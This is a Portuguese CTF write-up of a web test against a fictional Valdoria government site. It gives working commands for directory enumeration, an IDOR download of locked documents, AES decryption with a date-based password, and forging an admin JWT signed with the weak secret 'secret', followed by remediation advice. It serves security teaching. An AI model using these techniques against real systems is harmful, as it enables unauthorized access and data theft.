# 🏴 CTF Writeup — República Unida de Valdoria

> **Categoria:** Web Penetration Testing  
> **Dificuldade:** Intermediário  
> **Alvo:** https://republicavaldoria.online  
> **Objetivo:** Acessar o painel administrativo e extrair dados classificados  
> **Status:** ✅ Resolvido

---

## 📋 Índice

1. [Reconhecimento](#1-reconhecimento)
2. [Descoberta de Endpoints](#2-descoberta-de-endpoints)
3. [Análise de Documentos](#3-análise-de-documentos)
4. [Engenharia Reversa do Frontend](#4-engenharia-reversa-do-frontend)
5. [Criptoanálise — Operação Aurora Boreal](#5-criptoanálise--operação-aurora-boreal)
6. [JWT Forgery — Acesso ao Painel](#6-jwt-forgery--acesso-ao-painel)
7. [Flags Capturadas](#7-flags-capturadas)
8. [Vulnerabilidades Identificadas](#8-vulnerabilidades-identificadas)
9. [Recomendações de Correção](#9-recomendações-de-correção)
10. [Ferramentas Utilizadas](#10-ferramentas-utilizadas)

---

## 1. Reconhecimento

### Varredura inicial

```bash
# Enumeração de diretórios
gobuster dir -u https://republicavaldoria.online \
  -w /usr/share/wordlists/dirb/big.txt \
  -x php,html,txt,sql,bak,json

# Fingerprint tecnológico
whatweb https://republicavaldoria.online

# Verificação de arquivos comuns
curl https://republicavaldoria.online/robots.txt
```

### Resultados

- **Stack:** SvelteKit (SSR + client-side routing)
- **Infraestrutura:** AWS — IP `54.213.131.218`, certificado Amazon RSA
- **Páginas descobertas:** `/`, `/blog`, `/documentos`, `/contato`, `/alistamento`, `/administrator`
- **Diretório oculto:** `/administrator` — painel protegido por login + hCaptcha

---

## 2. Descoberta de Endpoints

### API de documentos

```bash
curl https://republicavaldoria.online/api/documents
```

**Resposta:** 5 documentos listados, 2 com `"locked": true`.

| Título | Classificado |
|--------|:------------:|
| Decreto Nº 1.247 — Comércio Interprovincial | ❌ |
| Relatório Anual de Produção Agrícola 2025 | ❌ |
| Lei Nº 8.991 — Código de Conduta | ❌ |
| Memorando Nº 0087/2026 — Contratação TI | 🔒 |
| Operação Aurora Boreal — Inteligência | 🔒 |

### IDOR — Download de documentos bloqueados

Apesar do `"locked": true` na listagem, os endpoints de download não validavam autenticação:

```bash
# Documento bloqueado acessível diretamente
curl https://republicavaldoria.online/api/documents/2898aded643bfc3f68d8d42b7012848b/download \
  -o aurora_boreal.pdf

curl https://republicavaldoria.online/api/documents/a46ed6282a1e70f160cf5b29c39cd82a/download \
  -o memorando_0087.pdf
```

---

## 3. Análise de Documentos

### Memorando 0087/2026 — Contratação Henry GreenBow

Documento classificado **Nível SIGMA** revelou informações do operador de TI:

- **Nome:** Henry GreenBow
- **Cargo:** Analista de Sistemas Sênior — Divisão de Sistemas Estratégicos
- **Nível de acesso:** MTI-II
- **Sistema:** SGRV (Sistema de Gerenciamento de Recursos de Valdoria)
- **Data de admissão:** 22 de janeiro de 2026 ← *usado como chave criptográfica*

### Operação Aurora Boreal

Documento classificado **Nível OMEGA**, conteúdo cifrado em AES-256-CBC.

```
Algoritmo:  AES-256-CBC
Derivação:  SHA-256
Software:   SPHINX v2.1.4-OMEGA
Semente:    Data de emissão do documento (DD-MM-AAAA)
```

---

## 4. Engenharia Reversa do Frontend

O SvelteKit compila a lógica da aplicação em arquivos JS públicos. Esses arquivos expunham todos os endpoints da API.

```bash
# Extraindo endpoints dos chunks JS buildados
curl -s "https://republicavaldoria.online/_app/immutable/chunks/DoJa5sn9.js" \
  | grep -iE "api|fetch|post|login"
```

### Endpoints descobertos

```javascript
POST /api/admin/login              // autenticação
GET  /api/admin/dashboard          // painel (requer Bearer token)
GET  /api/admin/files              // arquivos (requer Bearer token)
GET  /api/admin/files/:name/download
GET  /api/blogposts
GET  /api/documents
POST /api/contact
POST /api/enlist
```

### Fluxo de autenticação

```javascript
// Após login bem-sucedido, o token é armazenado no localStorage:
localStorage.setItem("valdoria_admin_token", a.token);

// O dashboard valida assim:
const i = localStorage.getItem("valdoria_admin_token");
if (!i) { redirect("/administrator"); return }

// E chama a API com Bearer token:
GET /api/admin/dashboard
Authorization: Bearer <token>
```

---

## 5. Criptoanálise — Operação Aurora Boreal

### Identificação da chave

O documento indicava que a semente era a **data de emissão (DD-MM-AAAA)**. Cruzando com a data do memorando de contratação, testou-se `22-01-2026`.

```bash
# Salvar o bloco cifrado (hex)
cat cifrado.hex | xxd -r -p > cifrado.bin

# Decifrar
openssl enc -aes-256-cbc -d \
  -in cifrado.bin \
  -out decifrado.txt \
  -pass pass:22-01-2026 \
  -pbkdf2

cat decifrado.txt
```

### Conteúdo decifrado

```
INFORMANTE INFILTRADO — IDENTIDADE REAL:
  Agente ECLIPSE → Tavares Lunik Bernardi
  Operação de contraespionagem em Nova Petrovsk

AGENTES ATIVOS:
  - FALCÃO  → Embaixada de Koranthia
  - SOMBRA  → Zona desmilitarizada
  - ECLIPSE → Nova Petrovsk (Tavares Lunik Bernardi)

ORÇAMENTO SECRETO:
  Total: V$ 847.000.000
  Canal: Fundo Soberano de Desenvolvimento — Conta 7781-X
```

---

## 6. JWT Forgery — Acesso ao Painel

### Vulnerabilidade

O servidor validava tokens JWT assinados com HS256, porém utilizava um **secret trivialmente fraco** (`"secret"`), permitindo a criação de tokens forjados.

### Exploit

```bash
# Gerar token forjado com PyJWT
python3 -c "
import jwt
token = jwt.encode(
  {
    'sub': 'operador',
    'role': 'administrador',
    'exp': 9999999999
  },
  'secret',
  algorithm='HS256'
)
print(token)
"

# Acessar a API do dashboard diretamente
curl -s https://republicavaldoria.online/api/admin/dashboard \
  -H "Authorization: Bearer <TOKEN_GERADO>"
```

### Acesso via navegador

```javascript
// Console do navegador (F12) em qualquer página do site:
localStorage.setItem("valdoria_admin_token", "<TOKEN_GERADO>")

// Navegar para:
// https://republicavaldoria.online/administrator/dashboard
```

### Resposta da API

```json
{
  "classification": "RESTRITO",
  "welcome": "Bem-vindo ao Painel da República Unida de Valdoria, operador",
  "user_role": "administrador",
  "modules": [
    {
      "id": "finance",
      "title": "Finanças Classificadas",
      "stats": {
        "fundo_soberano_secreto": "V$ 12.8 bilhões",
        "contas_offshore": 7,
        "transações_hoje": 156
      }
    },
    {
      "id": "intel",
      "title": "Inteligência Nacional",
      "stats": {
        "agentes_ativos": 47,
        "operações_em_curso": 12
      }
    }
  ]
}
```

---

## 7. Flags Capturadas

| Pergunta | Resposta |
|----------|----------|
| 💰 Valor do Fundo Soberano Secreto | **V$ 12.8 bilhões** |
| 🕵️ Identidade real do Agente ECLIPSE | **Tavares Lunik Bernardi** |

---

## 8. Vulnerabilidades Identificadas

### 🔴 Crítica — JWT Secret Fraco (CWE-1391)

O servidor assina tokens JWT com o secret `"secret"`, permitindo que qualquer atacante forge tokens válidos e acesse o painel administrativo sem credenciais legítimas.

- **CVSS:** 9.8 (Critical)
- **Impacto:** Acesso total ao painel administrativo

---

### 🔴 Crítica — IDOR em Download de Documentos (CWE-639)

Documentos marcados como `"locked": true` eram acessíveis diretamente via endpoint de download, sem qualquer validação de autenticação no servidor.

- **CVSS:** 8.6 (High)
- **Impacto:** Exfiltração de documentos ultrassecretos

---

### 🟠 Alta — Bypass de hCaptcha via API Direta (CWE-287)

O hCaptcha protegia apenas o formulário no frontend. A API `/api/admin/login` aceitava requisições diretas sem validar adequadamente o token do captcha, permitindo automação de tentativas de login.

- **CVSS:** 7.5 (High)
- **Impacto:** Possibilidade de brute force automatizado

---

### 🟡 Média — Exposição de Lógica de Negócio no JS (CWE-540)

O build do SvelteKit expõe publicamente todos os endpoints da API, estrutura de rotas e fluxo de autenticação nos arquivos JavaScript compilados.

- **CVSS:** 5.3 (Medium)
- **Impacto:** Facilita mapeamento da aplicação por atacantes

---

### 🟡 Média — Chave Criptográfica Derivada de Dado Previsível (CWE-321)

O documento Aurora Boreal usava a data de emissão como semente para derivar a chave AES-256. Datas são informações semi-públicas com espaço de busca trivialmente pequeno.

- **CVSS:** 5.9 (Medium)
- **Impacto:** Quebra da criptografia por força bruta trivial

---

## 9. Recomendações de Correção

### JWT Secret Fraco
```bash
# Gerar secret seguro (256 bits)
openssl rand -hex 64
```
- Usar secret aleatório com no mínimo 256 bits de entropia
- Armazenar em variável de ambiente, nunca hardcoded
- Implementar rotação periódica

### IDOR em Documentos
- Validar autenticação e autorização em **todos** os endpoints, incluindo downloads
- Implementar middleware de autenticação global no servidor

### hCaptcha
- Validar o token hCaptcha no servidor **antes** de processar qualquer requisição de login
- Implementar rate limiting por IP independente do captcha

### Chave Criptográfica
- Usar chaves aleatórias geradas por CSPRNG
- Nunca derivar chaves de datas ou informações previsíveis

### Exposição de JS
- Evitar expor detalhes sensíveis nos bundles frontend
- Toda validação sensível deve ocorrer exclusivamente no servidor

---

## 10. Ferramentas Utilizadas

| Ferramenta | Finalidade |
|------------|------------|
| `curl` | Requisições HTTP manuais e automação |
| `gobuster` | Enumeração de diretórios e arquivos |
| `openssl` | Decifragem AES-256-CBC |
| `python3` + `pyjwt` | Geração de tokens JWT forjados |
| `xxd` | Conversão hex → binário |
| Burp Suite | Interceptação e análise de requisições |
| Browser DevTools | Injeção de token no localStorage |

---

## Referências

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [CWE-1391: Use of Weak Credentials](https://cwe.mitre.org/data/definitions/1391.html)
- [CWE-639: Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html)
- [PortSwigger — JWT Attacks](https://portswigger.net/web-security/jwt)
- [JWT Security Best Practices — RFC 8725](https://www.rfc-editor.org/rfc/rfc8725)

---

*Writeup produzido para fins educacionais. Todas as atividades foram realizadas em ambiente CTF autorizado.*
